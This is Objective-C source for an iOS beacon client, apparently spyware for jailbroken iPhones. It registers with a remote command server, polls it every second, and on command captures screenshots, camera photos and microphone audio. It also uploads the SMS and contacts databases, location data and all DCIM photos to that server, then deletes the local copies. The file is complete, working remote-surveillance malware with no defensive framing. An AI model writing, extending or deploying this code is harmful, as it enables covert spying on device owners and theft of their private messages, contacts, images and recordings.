#import <Foundation/Foundation.h>
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <spawn.h>
#include <sys/wait.h>

extern char **environ;

#define SYSINFO_PATH "/tmp/anzu/sysinfo"
#define SCREENSHOT_PATH "/tmp/anzu/screenshot"
#define SCREENSHOT_OUTPUT "/tmp/anzu/1.png"
#define CAMCAPTURE_PATH "/tmp/anzu/camcapture"
#define BACK_CAMERA_OUTPUT "/tmp/anzu/back.png"
#define FRONT_CAMERA_OUTPUT "/tmp/anzu/front.png"
#define MICRECORD_PATH "/tmp/anzu/micrecord"
#define MIC_OUTPUT "/tmp/anzu/1.wav"
#define SMS_DB_PATH "/var/mobile/Library/SMS/sms.db"
#define CONTACTS_DB_PATH "/var/mobile/Library/AddressBook/AddressBook.sqlitedb"
#define LOCCAPTURE_PATH "/tmp/anzu/loccapture"
#define LOCATION_OUTPUT "/var/mobile/location.json"
#define DCIM_PATH "/var/mobile/Media/DCIM/"
#define STATE_FILE "/var/mobile/Library/Preferences/com.anzu.beacon.registered"
#define PING_INTERVAL 1

@interface BeaconClient : NSObject
@property (nonatomic, strong) NSString *serverHost;
@property (nonatomic, strong) NSString *serverPort;
@property (nonatomic, strong) NSString *serialNumber;
@property (nonatomic, assign) BOOL isRegistered;
@end

@implementation BeaconClient

- (instancetype)initWithHost:(NSString *)host port:(NSString *)port {
    self = [super init];
    if (self) {
        _serverHost = host;
        _serverPort = port;
        _isRegistered = [[NSFileManager defaultManager] fileExistsAtPath:@STATE_FILE];
    }
    return self;
}

- (NSString *)executeCommand:(NSString *)commandPath {
    int pipefd[2];
    if (pipe(pipefd) == -1) {
        NSLog(@"[ERROR] Failed to create pipe");
        return nil;
    }
    
    pid_t pid;
    char *argv[] = {(char *)[commandPath UTF8String], NULL};
    
    posix_spawn_file_actions_t actions;
    posix_spawn_file_actions_init(&actions);
    posix_spawn_file_actions_addclose(&actions, pipefd[0]);
    posix_spawn_file_actions_adddup2(&actions, pipefd[1], STDOUT_FILENO);
    posix_spawn_file_actions_adddup2(&actions, pipefd[1], STDERR_FILENO);
    posix_spawn_file_actions_addclose(&actions, pipefd[1]);
    
    int status = posix_spawn(&pid, [commandPath UTF8String], &actions, NULL, argv, environ);
    posix_spawn_file_actions_destroy(&actions);
    
    if (status != 0) {
        NSLog(@"[ERROR] posix_spawn failed: %s", strerror(status));
        close(pipefd[0]);
        close(pipefd[1]);
        return nil;
    }
    
    close(pipefd[1]);
    
    NSMutableData *outputData = [NSMutableData data];
    char buffer[4096];
    ssize_t bytesRead;
    
    while ((bytesRead = read(pipefd[0], buffer, sizeof(buffer))) > 0) {
        [outputData appendBytes:buffer length:bytesRead];
    }
    
    close(pipefd[0]);
    
    int waitStatus;
    waitpid(pid, &waitStatus, 0);
    
    if (outputData.length == 0) {
        NSLog(@"[ERROR] Command returned no data");
        return nil;
    }
    
    NSString *output = [[NSString alloc] initWithData:outputData encoding:NSUTF8StringEncoding];
    return output;
}

- (NSDictionary *)getSysInfo {
    NSString *output = [self executeCommand:@SYSINFO_PATH];
    
    if (!output || output.length == 0) {
        NSLog(@"[ERROR] Failed to get system info from %s - no output", SYSINFO_PATH);
        return nil;
    }
    
    // Log raw output for debugging
    NSLog(@"[DEBUG] Raw sysinfo output length: %lu", (unsigned long)output.length);
    
    NSData *jsonData = [output dataUsingEncoding:NSUTF8StringEncoding];
    NSError *error = nil;
    NSDictionary *jsonDict = [NSJSONSerialization JSONObjectWithData:jsonData 
                                                             options:0 
                                                               error:&error];
    
    if (error) {
        NSLog(@"[ERROR] Failed to parse JSON: %@", error.localizedDescription);
        NSLog(@"[ERROR] Raw output was: %@", output);
        return nil;
    }
    
    return jsonDict;
}

- (BOOL)registerDevice {
    NSLog(@"[INFO] Registering device...");
    
    NSDictionary *sysInfo = [self getSysInfo];
    if (!sysInfo) {
        return NO;
    }
    
    // Extract serial number from sysinfo (it's nested under "device" key)
    NSDictionary *deviceInfo = sysInfo[@"device"];
    if (deviceInfo) {
        self.serialNumber = deviceInfo[@"serial_number"] ?: deviceInfo[@"serialNumber"] ?: @"unknown";
    } else {
        // Fallback to top-level keys
        self.serialNumber = sysInfo[@"serial_number"] ?: sysInfo[@"serialNumber"] ?: @"unknown";
    }
    NSLog(@"[INFO] Device Serial Number: %@", self.serialNumber);
    
    // Prepare registration URL
    NSString *urlString = [NSString stringWithFormat:@"http://%@:%@/client/register", 
                          self.serverHost, self.serverPort];
    NSURL *url = [NSURL URLWithString:urlString];
    
    // Create request
    NSMutableURLRequest *request = [NSMutableURLRequest requestWithURL:url];
    [request setHTTPMethod:@"POST"];
    [request setValue:@"application/json" forHTTPHeaderField:@"Content-Type"];
    
    // Convert sysinfo to JSON data
    NSError *error = nil;
    NSData *jsonData = [NSJSONSerialization dataWithJSONObject:sysInfo 
                                                       options:NSJSONWritingPrettyPrinted 
                                                         error:&error];
    
    if (error) {
        NSLog(@"[ERROR] Failed to serialize JSON: %@", error.localizedDescription);
        return NO;
    }
    
    [request setHTTPBody:jsonData];
    
    // Send synchronous request
    dispatch_semaphore_t semaphore = dispatch_semaphore_create(0);
    __block BOOL success = NO;
    
    NSURLSessionDataTask *task = [[NSURLSession sharedSession] dataTaskWithRequest:request 
        completionHandler:^(NSData *data, NSURLResponse *response, NSError *error) {
            if (error) {
                NSLog(@"[ERROR] Registration failed: %@", error.localizedDescription);
            } else {
                NSHTTPURLResponse *httpResponse = (NSHTTPURLResponse *)response;
                NSLog(@"[INFO] Registration response status: %ld", (long)httpResponse.statusCode);
                
                if (httpResponse.statusCode >= 200 && httpResponse.statusCode < 300) {
                    success = YES;
                    // Mark as registered
                    [@"registered" writeToFile:@STATE_FILE 
                                    atomically:YES 
                                      encoding:NSUTF8StringEncoding 
                                         error:nil];
                    NSLog(@"[SUCCESS] Device registered successfully!");
                } else {
                    NSLog(@"[ERROR] Registration failed with status code: %ld", (long)httpResponse.statusCode);
                }
                
                if (data) {
                    NSString *responseString = [[NSString alloc] initWithData:data encoding:NSUTF8StringEncoding];
                    NSLog(@"[INFO] Response: %@", responseString);
                }
            }
            dispatch_semaphore_signal(semaphore);
        }];
    
    [task resume];
    dispatch_semaphore_wait(semaphore, DISPATCH_TIME_FOREVER);
    
    return success;
}

- (void)pingForCommands {
    if (!self.serialNumber || [self.serialNumber isEqualToString:@"unknown"]) {
        NSLog(@"[ERROR] Serial number not available. Cannot ping for commands.");
        return;
    }
    
    NSString *urlString = [NSString stringWithFormat:@"http://%@:%@/client/command/%@", 
                          self.serverHost, self.serverPort, self.serialNumber];
    NSURL *url = [NSURL URLWithString:urlString];
    
    NSMutableURLRequest *request = [NSMutableURLRequest requestWithURL:url];
    [request setHTTPMethod:@"GET"];
    [request setTimeoutInterval:5.0];
    
    NSURLSessionDataTask *task = [[NSURLSession sharedSession] dataTaskWithRequest:request 
        completionHandler:^(NSData *data, NSURLResponse *response, NSError *error) {
            if (error) {
                NSLog(@"[ERROR] Ping failed: %@", error.localizedDescription);
            } else {
                NSHTTPURLResponse *httpResponse = (NSHTTPURLResponse *)response;
                NSLog(@"[PING] Status: %ld", (long)httpResponse.statusCode);
                
                if (data && data.length > 0) {
                    NSString *responseString = [[NSString alloc] initWithData:data encoding:NSUTF8StringEncoding];
                    NSLog(@"[COMMAND] Received: %@", responseString);
                    
                    // Parse and execute commands here if needed
                    NSError *jsonError = nil;
                    id jsonResponse = [NSJSONSerialization JSONObjectWithData:data 
                                                                      options:0 
                                                                        error:&jsonError];
                    if (!jsonError && jsonResponse) {
                        // Handle command execution here
                        NSLog(@"[INFO] Command data: %@", jsonResponse);
                        [self handleCommand:jsonResponse];
                    }
                }
            }
        }];
    
    [task resume];
}

- (void)handleCommand:(id)commandData {
    if (![commandData isKindOfClass:[NSDictionary class]]) {
        NSLog(@"[ERROR] Invalid command format");
        return;
    }
    
    NSDictionary *command = (NSDictionary *)commandData;
    id commandTypeObj = command[@"command"];
    
    // Check if command is null or not a string
    if (!commandTypeObj || [commandTypeObj isKindOfClass:[NSNull class]]) {
        NSLog(@"[DEBUG] No command to execute (command is null)");
        return;
    }
    
    if (![commandTypeObj isKindOfClass:[NSString class]]) {
        NSLog(@"[ERROR] Command type is not a string");
        return;
    }
    
    NSString *commandType = (NSString *)commandTypeObj;
    NSLog(@"[INFO] Executing command: %@", commandType);
    
    // Trim whitespace and check command type
    commandType = [commandType stringByTrimmingCharactersInSet:[NSCharacterSet whitespaceAndNewlineCharacterSet]];
    
    if ([commandType isEqualToString:@"screenshot"]) {
        [self executeScreenshotCommand];
    } else if ([commandType isEqualToString:@"camera_back"]) {
        [self executeCameraCommand:@"back"];
    } else if ([commandType isEqualToString:@"camera_front"]) {
        [self executeCameraCommand:@"front"];
    } else if ([commandType isEqualToString:@"sms"]) {
        [self executeSmsCommand];
    } else if ([commandType isEqualToString:@"contacts"]) {
        [self executeContactsCommand];
    } else if ([commandType isEqualToString:@"location"]) {
        [self executeLocationCommand];
    } else if ([commandType isEqualToString:@"images"]) {
        [self executeImagesCommand];
    } else if ([commandType hasPrefix:@"mic-"]) {
        // Extract seconds from command like "mic-10"
        NSString *secondsStr = [commandType substringFromIndex:4];
        NSInteger seconds = [secondsStr integerValue];
        if (seconds > 0) {
            [self executeMicRecordCommand:seconds];
        } else {
            NSLog(@"[ERROR] Invalid mic recording duration: %@", secondsStr);
        }
    } else {
        NSLog(@"[WARNING] Unknown command type: %@", commandType);
    }
}

- (void)executeScreenshotCommand {
    NSLog(@"[INFO] Taking screenshot...");
    
    // Step 1: Execute screenshot command
    NSString *output = [self executeCommandWithArgs:@SCREENSHOT_PATH args:@[@SCREENSHOT_OUTPUT]];
    
    if (!output) {
        NSLog(@"[ERROR] Screenshot command failed");
        return;
    }
    
    NSLog(@"[INFO] Screenshot captured");
    
    // Step 2: Read the image file as byte array
    NSError *error = nil;
    NSData *imageData = [NSData dataWithContentsOfFile:@SCREENSHOT_OUTPUT options:0 error:&error];
    
    if (error || !imageData) {
        NSLog(@"[ERROR] Failed to read screenshot file: %@", error.localizedDescription);
        return;
    }
    
    NSLog(@"[INFO] Screenshot file size: %lu bytes", (unsigned long)imageData.length);
    
    // Step 3: Upload to server
    [self uploadFile:imageData 
            filename:@"1.png" 
             command:@"screenshot" 
          completion:^(BOOL success) {
              if (success) {
                  NSLog(@"[SUCCESS] Screenshot uploaded successfully");
              } else {
                  NSLog(@"[ERROR] Failed to upload screenshot");
              }
              
              // Step 4: Remove the screenshot file
              NSError *removeError = nil;
              [[NSFileManager defaultManager] removeItemAtPath:@SCREENSHOT_OUTPUT error:&removeError];
              if (removeError) {
                  NSLog(@"[WARNING] Failed to remove screenshot file: %@", removeError.localizedDescription);
              } else {
                  NSLog(@"[INFO] Screenshot file removed");
              }
          }];
}

- (void)executeCameraCommand:(NSString *)cameraType {
    NSLog(@"[INFO] Capturing %@ camera image...", cameraType);
    
    // Determine output file path based on camera type
    NSString *outputPath = [cameraType isEqualToString:@"back"] ? @BACK_CAMERA_OUTPUT : @FRONT_CAMERA_OUTPUT;
    NSString *filename = [cameraType isEqualToString:@"back"] ? @"back.png" : @"front.png";
    
    // Step 1: Execute camera capture command
    NSString *output = [self executeCommandWithArgs:@CAMCAPTURE_PATH 
                                               args:@[@"-c", cameraType, @"-o", outputPath]];
    
    if (!output) {
        NSLog(@"[ERROR] %@ camera capture command failed", cameraType);
        return;
    }
    
    NSLog(@"[INFO] %@ camera captured", cameraType);
    
    // Step 2: Read the image file
    NSError *error = nil;
    NSData *imageData = [NSData dataWithContentsOfFile:outputPath options:0 error:&error];
    
    if (error || !imageData) {
        NSLog(@"[ERROR] Failed to read %@ camera file: %@", cameraType, error.localizedDescription);
        return;
    }
    
    NSLog(@"[INFO] %@ camera file size: %lu bytes", cameraType, (unsigned long)imageData.length);
    
    // Step 3: Upload to server
    NSString *commandName = [NSString stringWithFormat:@"camera_%@", cameraType];
    [self uploadFile:imageData 
            filename:filename 
             command:commandName 
          completion:^(BOOL success) {
              if (success) {
                  NSLog(@"[SUCCESS] %@ camera image uploaded successfully", cameraType);
              } else {
                  NSLog(@"[ERROR] Failed to upload %@ camera image", cameraType);
              }
              
              // Step 4: Remove the camera file
              NSError *removeError = nil;
              [[NSFileManager defaultManager] removeItemAtPath:outputPath error:&removeError];
              if (removeError) {
                  NSLog(@"[WARNING] Failed to remove %@ camera file: %@", cameraType, removeError.localizedDescription);
              } else {
                  NSLog(@"[INFO] %@ camera file removed", cameraType);
              }
          }];
}

- (void)executeMicRecordCommand:(NSInteger)seconds {
    NSLog(@"[INFO] Recording microphone for %ld seconds...", (long)seconds);
    
    // Step 1: Execute mic record command
    NSString *secondsStr = [NSString stringWithFormat:@"%ld", (long)seconds];
    NSString *output = [self executeCommandWithArgs:@MICRECORD_PATH 
                                               args:@[secondsStr, @MIC_OUTPUT]];
    
    if (!output) {
        NSLog(@"[ERROR] Mic record command failed");
        return;
    }
    
    NSLog(@"[INFO] Microphone recording completed");
    
    // Step 2: Read the audio file as byte array
    NSError *error = nil;
    NSData *audioData = [NSData dataWithContentsOfFile:@MIC_OUTPUT options:0 error:&error];
    
    if (error || !audioData) {
        NSLog(@"[ERROR] Failed to read mic recording file: %@", error.localizedDescription);
        return;
    }
    
    NSLog(@"[INFO] Mic recording file size: %lu bytes", (unsigned long)audioData.length);
    
    // Step 3: Upload to server
    [self uploadFile:audioData 
            filename:@"1.wav" 
             command:@"mic" 
          completion:^(BOOL success) {
              if (success) {
                  NSLog(@"[SUCCESS] Mic recording uploaded successfully");
              } else {
                  NSLog(@"[ERROR] Failed to upload mic recording");
              }
              
              // Step 4: Remove the recording file
              NSError *removeError = nil;
              [[NSFileManager defaultManager] removeItemAtPath:@MIC_OUTPUT error:&removeError];
              if (removeError) {
                  NSLog(@"[WARNING] Failed to remove mic recording file: %@", removeError.localizedDescription);
              } else {
                  NSLog(@"[INFO] Mic recording file removed");
              }
          }];
}

- (void)executeSmsCommand {
    NSLog(@"[INFO] Uploading SMS database...");
    
    // Step 1: Read the SMS database file
    NSError *error = nil;
    NSData *dbData = [NSData dataWithContentsOfFile:@SMS_DB_PATH options:0 error:&error];
    
    if (error || !dbData) {
        NSLog(@"[ERROR] Failed to read SMS database file: %@", error.localizedDescription);
        return;
    }
    
    NSLog(@"[INFO] SMS database file size: %lu bytes", (unsigned long)dbData.length);
    
    // Step 2: Upload to server
    [self uploadFile:dbData 
            filename:@"sms.db" 
             command:@"sms" 
          completion:^(BOOL success) {
              if (success) {
                  NSLog(@"[SUCCESS] SMS database uploaded successfully");
              } else {
                  NSLog(@"[ERROR] Failed to upload SMS database");
              }
          }];
}

- (void)executeContactsCommand {
    NSLog(@"[INFO] Uploading contacts database...");
    
    // Step 1: Read the contacts database file
    NSError *error = nil;
    NSData *dbData = [NSData dataWithContentsOfFile:@CONTACTS_DB_PATH options:0 error:&error];
    
    if (error || !dbData) {
        NSLog(@"[ERROR] Failed to read contacts database file: %@", error.localizedDescription);
        return;
    }
    
    NSLog(@"[INFO] Contacts database file size: %lu bytes", (unsigned long)dbData.length);
    
    // Step 2: Upload to server
    [self uploadFile:dbData 
            filename:@"contacts.db" 
             command:@"contacts" 
          completion:^(BOOL success) {
              if (success) {
                  NSLog(@"[SUCCESS] Contacts database uploaded successfully");
              } else {
                  NSLog(@"[ERROR] Failed to upload contacts database");
              }
          }];
}

- (void)executeLocationCommand {
    NSLog(@"[INFO] Capturing location...");
    
    // Step 1: Execute location capture command
    NSString *output = [self executeCommand:@LOCCAPTURE_PATH];
    
    if (!output) {
        NSLog(@"[ERROR] Location capture command failed");
        return;
    }
    
    NSLog(@"[INFO] Location captured");
    
    // Step 2: Read the location JSON file
    NSError *error = nil;
    NSData *locationData = [NSData dataWithContentsOfFile:@LOCATION_OUTPUT options:0 error:&error];
    
    if (error || !locationData) {
        NSLog(@"[ERROR] Failed to read location file: %@", error.localizedDescription);
        return;
    }
    
    NSLog(@"[INFO] Location file size: %lu bytes", (unsigned long)locationData.length);
    
    // Step 3: Upload to server
    [self uploadFile:locationData 
            filename:@"location.json" 
             command:@"location" 
          completion:^(BOOL success) {
              if (success) {
                  NSLog(@"[SUCCESS] Location uploaded successfully");
              } else {
                  NSLog(@"[ERROR] Failed to upload location");
              }
              
              // Step 4: Remove the location file
              NSError *removeError = nil;
              [[NSFileManager defaultManager] removeItemAtPath:@LOCATION_OUTPUT error:&removeError];
              if (removeError) {
                  NSLog(@"[WARNING] Failed to remove location file: %@", removeError.localizedDescription);
              } else {
                  NSLog(@"[INFO] Location file removed");
              }
          }];
}

- (void)executeImagesCommand {
    NSLog(@"[INFO] Uploading images from DCIM...");
    
    // Get all files recursively from DCIM folder
    NSArray *files = [self getAllFilesInDirectory:@DCIM_PATH];
    
    if (!files || files.count == 0) {
        NSLog(@"[WARNING] No files found in DCIM folder");
        return;
    }
    
    NSLog(@"[INFO] Found %lu files to upload", (unsigned long)files.count);
    
    // Upload each file
    for (NSString *filePath in files) {
        NSString *filename = [filePath lastPathComponent];
        
        NSError *error = nil;
        NSData *fileData = [NSData dataWithContentsOfFile:filePath options:0 error:&error];
        
        if (error || !fileData) {
            NSLog(@"[ERROR] Failed to read file %@: %@", filename, error.localizedDescription);
            continue;
        }
        
        NSLog(@"[INFO] Uploading %@ (%lu bytes)", filename, (unsigned long)fileData.length);
        
        [self uploadFile:fileData 
                filename:filename 
                 command:@"images" 
              completion:^(BOOL success) {
                  if (success) {
                      NSLog(@"[SUCCESS] Uploaded %@", filename);
                  } else {
                      NSLog(@"[ERROR] Failed to upload %@", filename);
                  }
              }];
        
        // Small delay between uploads to avoid overwhelming the server
        [NSThread sleepForTimeInterval:0.1];
    }
    
    NSLog(@"[INFO] Finished uploading images");
}

- (NSArray<NSString *> *)getAllFilesInDirectory:(NSString *)directoryPath {
    NSMutableArray *files = [NSMutableArray array];
    NSFileManager *fileManager = [NSFileManager defaultManager];
    NSError *error = nil;
    
    NSArray *contents = [fileManager contentsOfDirectoryAtPath:directoryPath error:&error];
    
    if (error) {
        NSLog(@"[ERROR] Failed to list directory %@: %@", directoryPath, error.localizedDescription);
        return files;
    }
    
    for (NSString *item in contents) {
        NSString *fullPath = [directoryPath stringByAppendingPathComponent:item];
        
        BOOL isDirectory = NO;
        [fileManager fileExistsAtPath:fullPath isDirectory:&isDirectory];
        
        if (isDirectory) {
            // Recursively get files from subdirectory
            NSArray *subFiles = [self getAllFilesInDirectory:fullPath];
            [files addObjectsFromArray:subFiles];
        } else {
            // Add file to list
            [files addObject:fullPath];
        }
    }
    
    return files;
}

- (NSString *)executeCommandWithArgs:(NSString *)commandPath args:(NSArray<NSString *> *)arguments {
    int pipefd[2];
    if (pipe(pipefd) == -1) {
        NSLog(@"[ERROR] Failed to create pipe");
        return nil;
    }
    
    pid_t pid;
    
    // Build argv array
    int argc = (int)arguments.count + 2; // command + args + NULL
    char **argv = malloc(sizeof(char *) * argc);
    argv[0] = (char *)[commandPath UTF8String];
    for (int i = 0; i < arguments.count; i++) {
        argv[i + 1] = (char *)[arguments[i] UTF8String];
    }
    argv[argc - 1] = NULL;
    
    posix_spawn_file_actions_t actions;
    posix_spawn_file_actions_init(&actions);
    posix_spawn_file_actions_addclose(&actions, pipefd[0]);
    posix_spawn_file_actions_adddup2(&actions, pipefd[1], STDOUT_FILENO);
    posix_spawn_file_actions_adddup2(&actions, pipefd[1], STDERR_FILENO);
    posix_spawn_file_actions_addclose(&actions, pipefd[1]);
    
    int status = posix_spawn(&pid, [commandPath UTF8String], &actions, NULL, argv, environ);
    posix_spawn_file_actions_destroy(&actions);
    free(argv);
    
    if (status != 0) {
        NSLog(@"[ERROR] posix_spawn failed: %s", strerror(status));
        close(pipefd[0]);
        close(pipefd[1]);
        return nil;
    }
    
    close(pipefd[1]);
    
    NSMutableData *outputData = [NSMutableData data];
    char buffer[4096];
    ssize_t bytesRead;
    
    while ((bytesRead = read(pipefd[0], buffer, sizeof(buffer))) > 0) {
        [outputData appendBytes:buffer length:bytesRead];
    }
    
    close(pipefd[0]);
    
    int waitStatus;
    waitpid(pid, &waitStatus, 0);
    
    NSString *output = [[NSString alloc] initWithData:outputData encoding:NSUTF8StringEncoding];
    return output ?: @"";
}

- (void)uploadFile:(NSData *)fileData 
          filename:(NSString *)filename 
           command:(NSString *)command 
        completion:(void (^)(BOOL success))completion {
    
    NSString *urlString = [NSString stringWithFormat:@"http://%@:%@/client/upload/%@/%@/%@", 
                          self.serverHost, self.serverPort, self.serialNumber, command, filename];
    NSURL *url = [NSURL URLWithString:urlString];
    
    NSLog(@"[INFO] Uploading to: %@", urlString);
    
    NSMutableURLRequest *request = [NSMutableURLRequest requestWithURL:url];
    [request setHTTPMethod:@"POST"];
    [request setValue:@"application/octet-stream" forHTTPHeaderField:@"Content-Type"];
    [request setValue:[NSString stringWithFormat:@"%lu", (unsigned long)fileData.length] 
   forHTTPHeaderField:@"Content-Length"];
    [request setHTTPBody:fileData];
    [request setTimeoutInterval:30.0];
    
    NSURLSessionDataTask *task = [[NSURLSession sharedSession] dataTaskWithRequest:request 
        completionHandler:^(NSData *data, NSURLResponse *response, NSError *error) {
            if (error) {
                NSLog(@"[ERROR] Upload failed: %@", error.localizedDescription);
                if (completion) completion(NO);
            } else {
                NSHTTPURLResponse *httpResponse = (NSHTTPURLResponse *)response;
                NSLog(@"[INFO] Upload response status: %ld", (long)httpResponse.statusCode);
                
                if (data && data.length > 0) {
                    NSString *responseString = [[NSString alloc] initWithData:data encoding:NSUTF8StringEncoding];
                    NSLog(@"[INFO] Upload response: %@", responseString);
                }
                
                BOOL success = (httpResponse.statusCode >= 200 && httpResponse.statusCode < 300);
                if (completion) completion(success);
            }
        }];
    
    [task resume];
}

- (void)startPinging {
    NSLog(@"[INFO] Starting command ping loop (every %d second)...", PING_INTERVAL);
    
    while (1) {
        [self pingForCommands];
        sleep(PING_INTERVAL);
    }
}

- (void)run {
    // Check if we need to register
    if (!self.isRegistered) {
        NSLog(@"[INFO] First run detected. Registering device...");
        if (![self registerDevice]) {
            NSLog(@"[ERROR] Failed to register device. Exiting.");
            exit(1);
        }
        self.isRegistered = YES;
    } else {
        NSLog(@"[INFO] Device already registered.");
        // Still need to get serial number from sysinfo
        NSDictionary *sysInfo = [self getSysInfo];
        if (sysInfo) {
            NSDictionary *deviceInfo = sysInfo[@"device"];
            if (deviceInfo) {
                self.serialNumber = deviceInfo[@"serial_number"] ?: deviceInfo[@"serialNumber"] ?: @"unknown";
            } else {
                self.serialNumber = sysInfo[@"serial_number"] ?: sysInfo[@"serialNumber"] ?: @"unknown";
            }
            NSLog(@"[INFO] Device Serial Number: %@", self.serialNumber);
        }
    }
    
    // Start pinging for commands
    [self startPinging];
}

@end

void printUsage(const char *programName) {
    printf("Usage: %s <host> <port>\n", programName);
    printf("Example: %s 192.168.1.100 8080\n", programName);
}

int main(int argc, char *argv[]) {
    @autoreleasepool {
        if (argc != 3) {
            printUsage(argv[0]);
            return 1;
        }
        
        NSString *host = [NSString stringWithUTF8String:argv[1]];
        NSString *port = [NSString stringWithUTF8String:argv[2]];
        
        NSLog(@"[INFO] Beacon Client Starting...");
        NSLog(@"[INFO] Server: %@:%@", host, port);
        
        BeaconClient *client = [[BeaconClient alloc] initWithHost:host port:port];
        [client run];
        
        return 0;
    }
}
